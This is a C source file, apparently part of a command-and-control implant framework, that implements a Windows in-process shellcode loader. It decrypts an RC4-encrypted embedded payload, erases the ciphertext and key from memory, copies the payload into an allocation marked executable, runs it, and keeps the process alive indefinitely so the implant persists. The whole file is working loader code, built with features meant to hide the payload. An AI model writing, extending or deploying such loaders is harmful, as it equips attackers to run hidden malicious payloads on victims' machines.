/*
 * Minimal in-process shellcode runner. Selected with --inject self and built
 * as a plain executable: no staged DLL, no reflective mapping, no injection,
 * no syscall spoofing, no child process.
 *
 * The embedded blob is RC4-encrypted at rest. This file decrypts it, copies it
 * into one private allocation, marks the allocation executable, and calls the
 * entry. The process stays resident after the call so a payload that returns
 * from its first thread cannot be torn down by the host exiting.
 */
#include <windows.h>
#include <winsock2.h>

#include <stddef.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#include "api.h"
#include "config.h"
#include "util/rc4.h"
#include "winapi.h"

#if !defined(SELF_LOAD) || !defined(STAGED_LOADER_MINIMAL)
#error "selfload.c requires SELF_LOAD and STAGED_LOADER_MINIMAL"
#endif

extern const unsigned char staged_loader_payload_start[];
extern const unsigned char staged_loader_payload_end[];
extern const unsigned char staged_loader_key_start[];
extern const unsigned char staged_loader_key_end[];

/* erase_bytes zeroes embedded image data even when the page is read-only. */
static void erase_bytes(const void *ptr, size_t len) {
  SYSTEM_INFO si;
  uintptr_t addr;
  uintptr_t start;
  uintptr_t end;
  DWORD page;
  DWORD old = 0;

  if (ptr == NULL || len == 0) {
    return;
  }
  GetSystemInfo(&si);
  page = si.dwPageSize != 0 ? si.dwPageSize : 4096u;
  addr = (uintptr_t)ptr;
  if (len > UINTPTR_MAX - addr) {
    return;
  }
  start = addr & ~((uintptr_t)page - 1);
  end = (addr + len + (uintptr_t)page - 1) & ~((uintptr_t)page - 1);
  if (!VirtualProtect((void *)start, (SIZE_T)(end - start), PAGE_READWRITE,
                      &old)) {
    return;
  }
  SecureZeroMemory((void *)ptr, len);
  (void)VirtualProtect((void *)start, (SIZE_T)(end - start), old, &old);
}

static int run_payload(void) {
  const size_t enc_len =
      (size_t)(staged_loader_payload_end - staged_loader_payload_start);
  const size_t key_len =
      (size_t)(staged_loader_key_end - staged_loader_key_start);
  unsigned char *plain = NULL;
  size_t plain_len = 0;
  void *image = NULL;
  DWORD old = 0;

  if (rc4_decrypt_alloc(staged_loader_payload_start, enc_len,
                        staged_loader_key_start, key_len, &plain,
                        &plain_len) != 0) {
    erase_bytes(staged_loader_key_start, key_len);
    erase_bytes(staged_loader_payload_start, enc_len);
    return 1;
  }
  /* The plaintext copy exists; the embedded ciphertext and key are no longer
   * needed. */
  erase_bytes(staged_loader_key_start, key_len);
  erase_bytes(staged_loader_payload_start, enc_len);
  image = c2_win_alloc(NULL, plain_len, PAGE_READWRITE);
  if (image == NULL) {
    SecureZeroMemory(plain, plain_len);
    free(plain);
    return 1;
  }
  memcpy(image, plain, plain_len);
  SecureZeroMemory(plain, plain_len);
  free(plain);

  if (!VirtualProtect(image, plain_len, PAGE_EXECUTE_READ, &old)) {
    c2_win_free(image);
    return 1;
  }
  FlushInstructionCache(GetCurrentProcess(), image, plain_len);

  ((void(WINAPI *)(void *))image)(NULL);
  Sleep(INFINITE);
  return 0;
}

int main(void) {
  if (c2_win_api_init() != 0)
    return 1;
  return run_payload();
}
